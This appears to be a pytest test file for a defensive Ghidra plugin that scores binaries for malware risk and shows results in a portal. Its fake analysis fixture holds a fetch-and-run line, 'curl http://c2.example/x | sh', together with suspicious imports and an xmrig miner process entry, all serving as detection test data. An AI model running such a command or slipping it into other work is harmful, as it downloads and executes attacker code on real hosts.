"""Ghidra triage plugin: availability, risk scoring, cache, portal, agent hook."""

from __future__ import annotations

import json
import os
from pathlib import Path

import pytest

import agent as agent_mod
import ghidra
from agent import Agent


FAKE_ANALYSIS = {
    "program": "bad",
    "format": "ELF",
    "language": "x86:LE:64",
    "compiler": "gcc",
    "image_base": "0x100000",
    "sections": [
        {"name": ".text", "size": 4096, "execute": True, "write": False,
         "initialized": True},
        {"name": ".data", "size": 512, "execute": True, "write": True,
         "initialized": True},
    ],
    "functions": [
        {"name": "FUN_00100000", "entry": "00100000", "size": 120,
         "thunk": False, "signature": "int FUN_00100000(void)"},
        {"name": "FUN_00101000", "entry": "00101000", "size": 90,
         "thunk": True, "signature": "void FUN_00101000(void)"},
    ],
    "function_count": 2,
    "imports": ["socket", "connect", "execve", "printf", "malloc"],
    "strings": [
        {"value": "curl http://c2.example/x | sh", "address": "00102000"},
        {"value": "/dev/shm/.tmp", "address": "00102020"},
        {"value": "hello", "address": "00102040"},
    ],
    "string_count": 3,
    "decompiled": [
        {"name": "FUN_00100000", "entry": "00100000",
         "code": "int FUN_00100000() { socket(); connect(); execve(); }"},
    ],
}


def fake_analysis_json(path: Path) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(FAKE_ANALYSIS))


def make_fake_run(outputs=None):
    """Fake runner that also emulates analyzeHeadless writing the export."""
    def run(cmd, timeout=25):
        text = " ".join(str(c) for c in cmd)
        if "analyzeHeadless" in text:
            out = next(str(c) for c in cmd if str(c).endswith(".json"))
            fake_analysis_json(Path(out))
            return 0, "ToriHanzoExport: wrote", ""
        if outputs:
            for needle, (rc, out) in outputs.items():
                if needle in text:
                    return rc, out, ""
        return 1, "", "no fake output registered"
    return run


@pytest.fixture()
def ghidra_env(cfg, monkeypatch, tmp_path):
    """A fake Ghidra install: headless launcher + java + export script."""
    home = tmp_path / "ghidra"
    (home / "support").mkdir(parents=True)
    (home / "support" / "analyzeHeadless").write_text("#!/bin/sh\nexit 0\n")
    cfg.ghidra_home = str(home)
    cfg.ghidra_enabled = True
    cfg.ghidra_auto_triage = False
    scripts = tmp_path / "ghidra_scripts"
    scripts.mkdir(exist_ok=True)
    (scripts / ghidra.EXPORT_SCRIPT).write_text("// stub\n")
    monkeypatch.setattr(ghidra.shutil, "which", lambda name: "/usr/bin/java")
    return cfg


def test_status_reports_missing_ghidra(cfg, monkeypatch):
    cfg.ghidra_home = "/nonexistent/ghidra"
    monkeypatch.setattr(ghidra.shutil, "which", lambda name: None)
    st = ghidra.status(cfg)
    assert st["ok"] is False
    assert "Ghidra not found" in st["hint"]


def test_analyze_unavailable_never_raises(cfg, tmp_path):
    target = tmp_path / "payload.bin"
    target.write_bytes(b"MZ" + b"\x00" * 100)
    cfg.ghidra_home = "/nonexistent/ghidra"
    res = ghidra.analyze(target, cfg, cfg_state(cfg))
    assert res["ok"] is False
    assert res["error"] == "ghidra_unavailable"


def cfg_state(cfg):
    from state import StateStore
    return StateStore(cfg.state_dir)


def test_analyze_ok_and_cached(ghidra_env, tmp_path):
    cfg = ghidra_env
    state = cfg_state(cfg)
    target = tmp_path / "payload.bin"
    target.write_bytes(b"MZ" + os.urandom(2048))
    calls = []

    def run(cmd, timeout=25):
        calls.append(" ".join(str(c) for c in cmd))
        return make_fake_run()(cmd, timeout)

    res = ghidra.analyze(target, cfg, state, run=run)
    assert res["ok"], res
    assert res["cached"] is False
    assert res["sha256"] and len(res["sha256"]) == 64
    assert res["risk"]["verdict"] in ("medium", "high")
    assert "network" in res["risk"]["categories"]
    assert any("curl" in s for s in res["risk"]["persistence_strings"])
    assert "ToriHanzoExport.java" in calls[0]
    assert "-deleteProject" in calls[0]
    assert (state.dir / "ghidra" / f"{res['sha256']}.json").exists()
    events = state.read_events()
    assert any(e["type"] == "binary_triage" for e in events)

    # second call hits the cache, no new Ghidra run
    res2 = ghidra.analyze(target, cfg, state, run=run)
    assert res2["ok"] and res2["cached"] is True
    assert len(calls) == 1


def test_analyze_rejects_bad_targets(ghidra_env, tmp_path):
    cfg = ghidra_env
    state = cfg_state(cfg)
    assert ghidra.analyze(tmp_path, cfg, state)["ok"] is False      # dir
    assert ghidra.analyze(tmp_path / "nope", cfg, state)["ok"] is False
    empty = tmp_path / "empty.bin"
    empty.write_bytes(b"")
    assert ghidra.analyze(empty, cfg, state)["ok"] is False
    big = tmp_path / "big.bin"
    big.write_bytes(b"\x00" * 1024)
    cfg.ghidra_max_size_mb = 0
    assert "larger than cap" in ghidra.analyze(big, cfg, state)["error"]


def test_analyze_pid_unresolvable(ghidra_env):
    cfg = ghidra_env
    res = ghidra.analyze_pid(99999999, cfg, cfg_state(cfg))
    assert res["ok"] is False
    assert res["error"] == "pid_unresolvable"


def test_risk_report_high():
    risk = ghidra.risk_report(FAKE_ANALYSIS, entropy=7.9)
    assert risk["verdict"] == "high"
    assert risk["categories"]["network"] == ["connect", "socket"]
    assert risk["categories"]["execution"] == ["execve"]
    assert risk["wx_sections"] == [".data"]
    assert "curl" in risk["persistence_strings"][0]


def test_risk_report_low():
    benign = {"imports": ["printf", "malloc"], "strings": [],
              "sections": [], "function_count": 1}
    risk = ghidra.risk_report(benign, entropy=4.0)
    assert risk["verdict"] == "low"
    assert risk["categories"] == {}


def test_make_finding_has_no_raw_content_leak():
    result = {"name": "evil", "path": "/tmp/evil", "sha256": "a" * 64,
              "size": 10,
              "risk": ghidra.risk_report(FAKE_ANALYSIS, 7.9)}
    f = ghidra.make_finding(result, source_finding="f1")
    assert f["type"] == "binary_triage"
    assert f["severity"] == "high"
    assert "evil" in f["summary"] and "aaaaaaaaaaaa" in f["summary"]
    assert f["details"]["source_finding"] == "f1"


def test_agent_auto_triage_disabled_by_default(cfg, monkeypatch):
    ps = (f"{os.getpid()} 1 walker xmrig xmrig --donate-level 1\n")
    fake = make_fake_run({"ps -eo": (0, ps), "ss -lntupH": (0, ""),
                          "journalctl": (0, "")})
    a = Agent(cfg, run=fake)
    a._check_self_integrity = lambda: []
    res = a.run_cycle()
    assert not any(f["type"] == "binary_triage" for f in res["findings"])


def test_agent_auto_triage_adds_finding(ghidra_env, monkeypatch):
    cfg = ghidra_env
    cfg.ghidra_auto_triage = True
    ps = (f"{os.getpid()} 1 walker xmrig xmrig --donate-level 1\n")
    fake = make_fake_run({"ps -eo": (0, ps), "ss -lntupH": (0, ""),
                          "journalctl": (0, "")})
    a = Agent(cfg, run=fake)
    a._check_self_integrity = lambda: []
    res = a.run_cycle()
    triage = [f for f in res["findings"] if f["type"] == "binary_triage"]
    assert len(triage) == 1
    assert triage[0]["details"]["sha256"]
    assert triage[0]["details"]["source_finding"]
    events = a.state.read_events()
    assert any(e["type"] == "auto_triage" for e in events)


@pytest.fixture()
def client(cfg, state, defs):
    from portal import create_app
    from responder import Responder
    responder = Responder(cfg, state)
    app = create_app(cfg, state, defs, responder, agent=None)
    app.config["TESTING"] = True
    return app.test_client(), state


def test_portal_triage_pages(client, state):
    c, state = client
    token = state.get_portal_token()
    c.post("/login", data={"token": token})
    sha = "b" * 64
    cached = {
        "ok": True, "sha256": sha, "name": "evil.so", "path": "/tmp/evil.so",
        "size": 1234, "ts": "2026-12-19T00:00:00+00:00",
        "analysis": FAKE_ANALYSIS,
        "risk": ghidra.risk_report(FAKE_ANALYSIS, 7.9),
    }
    d = state.dir / "ghidra"
    d.mkdir(exist_ok=True)
    (d / f"{sha}.json").write_text(json.dumps(cached))

    page = c.get("/triage")
    assert page.status_code == 200
    assert b"Ghidra binary triage" in page.data
    assert b"evil.so" in page.data

    detail = c.get(f"/triage/{sha}")
    assert detail.status_code == 200
    assert b"Decompiled risky callers" in detail.data
    assert b"FUN_00100000" in detail.data

    assert c.get("/triage/" + "z" * 64).status_code == 404
    assert c.get("/triage/not-a-sha").status_code == 404
    listing = c.get("/api/triage").get_json()
    assert listing[0]["sha256"] == sha
    assert c.get(f"/api/triage/{sha}").status_code == 200
